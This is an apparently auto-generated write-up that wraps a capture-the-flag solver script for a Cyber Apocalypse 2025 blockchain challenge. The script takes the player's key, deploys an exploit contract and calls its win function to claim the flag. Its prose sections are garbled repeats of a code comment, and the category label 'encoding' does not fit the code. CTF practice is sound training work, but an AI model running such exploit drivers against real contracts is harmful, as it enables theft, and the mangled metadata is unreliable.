# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7E80EEB86D134AC0`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: blockchain/Eldorion [Very Easy]/htb/solver.py
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/blockchain/Eldorion%20[Very%20Easy]/htb/solver.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

!/usr/bin/env python3 ### connect to challenge handler and get connection info ##

## Concept

!/usr/bin/env python3 ### connect to challenge handler and get connection info ##

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- miscellaneous
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 ### connect to challenge handler and get connection info ##

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
#!/usr/bin/env python3

import solcx
from web3 import Web3
from eth_account import Account
from pwn import remote, context, args

context.log_level = "DEBUG"

if args.REMOTE:
    IP = args.HOST
    RPC_PORT = int(args.RPC_PORT)
    TCP_PORT = int(args.HANDLER_PORT)
    RPC_URL = f"http://{IP}:{RPC_PORT}/"
    HANDLER_URL = (IP, TCP_PORT)
else:
    RPC_URL = "http://localhost:8888/"
    HANDLER_URL = ("localhost", 8000)

if __name__ == "__main__":
    connection_info = {}
    handler_host, handler_port = HANDLER_URL
    
    ### connect to challenge handler and get connection info ##
    with remote(handler_host, handler_port) as p:
        p.sendlineafter(b": ", b"1")
        data = p.recvall()

    lines = data.decode().split('\n')
    for line in lines:
        if line.startswith("[*]"):
            continue
        if line:
            key, value = line.split(': ')
            key = key.strip()
            value = value.strip()
            connection_info[key] = value

    player_pvk = connection_info['Player Private Key']
    setup_addr = connection_info['Setup contract']
    target_addr = connection_info['Target contract']
    player_account = Account.from_key(player_pvk)
    print(f"[+] Player Address: {player_account.address}")
    print(f"[+] Setup Contract Address: {setup_addr}")
    print(f"[+] Target Contract Address: {target_addr}")
    
    with open("contracts/out/Exploit.sol/Exploit.json") as f:
        exploit_code = f.read()

    print("[*] Compiling exploit contracts...")
    solc_version = solcx.install_solc(version="0.8.28", show_progress=True)
    solcx.set_solc_version(solc_version)
    
    exploit_compiled = solcx.compile_files(
        ["contracts/src/Exploit.sol"],
        output_values=["abi", "bin"]
    )["contracts/src/Exploit.sol:Exploit"]

    exploit_abi = exploit_compiled["abi"]
    exploit_bytecode = exploit_compiled["bin"]

    ### exploitation ###
    w3 = Web3(Web3.HTTPProvider(RPC_URL))
    assert w3.is_connected(), "Failed to connect to RPC"
    print(f"[*] Connected to RPC {RPC_URL}")

    # deploy exploit contract
    Exploit = w3.eth.contract(abi=exploit_abi, bytecode=exploit_bytecode)
    try:
        deploy_tx = Exploit.constructor().build_transaction({
                'from': player_account.address,
                'nonce': w3.eth.get_transaction_count(player_account.address)
        })
        tx_hash_deploy = w3.eth.send_transaction(deploy_tx)
        print(f"    [>] Sent deploy exploit contract transaction: <REDACTED_FLAG>")
        rcpt_deploy = w3.eth.wait_for_transaction_receipt(tx_hash_deploy)
        print(f"    [>] Deploy exploit contract transaction mined. Status: {rcpt_deploy.status}")
        exploit_addr = rcpt_deploy.contractAddress
        print(f"    [>] Exploit contract deployed at: {exploit_addr}")
    except Exception as e:
        print(f"[!] Failed to send deploy exploit contract transaction: {e}")

    # call win function
    exploit_contract = w3.eth.contract(address=exploit_addr, abi=exploit_abi)
    try:
        tx_hash_win = exploit_contract.functions.win(target_addr).build_transaction({
            'from': player_account.address,
            'nonce': w3.eth.get_transaction_count(player_account.address)
        })
        tx_hash_win = w3.eth.send_transaction(tx_hash_win)
        print(f"    [>] Sent win transaction: <REDACTED_FLAG>")
        rcpt_win = w3.eth.wait_for_transaction_receipt(tx_hash_win)
        print(f"    [>] Win transaction mined. Status: {rcpt_win.status}")
    except Exception as e:
        print(f"[!] Failed to send win transaction")

    ### get flag ###
    with remote(handler_host, handler_port) as p:
        p.sendlineafter(b": ", b"3")
        flag = p.recvall().decode()
    if "HTB" in flag:
        print(f"\n\n[*] {flag}")
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `blockchain/Eldorion [Very Easy]/htb/solver.py`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/blockchain/Eldorion%20[Very%20Easy]/htb/solver.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
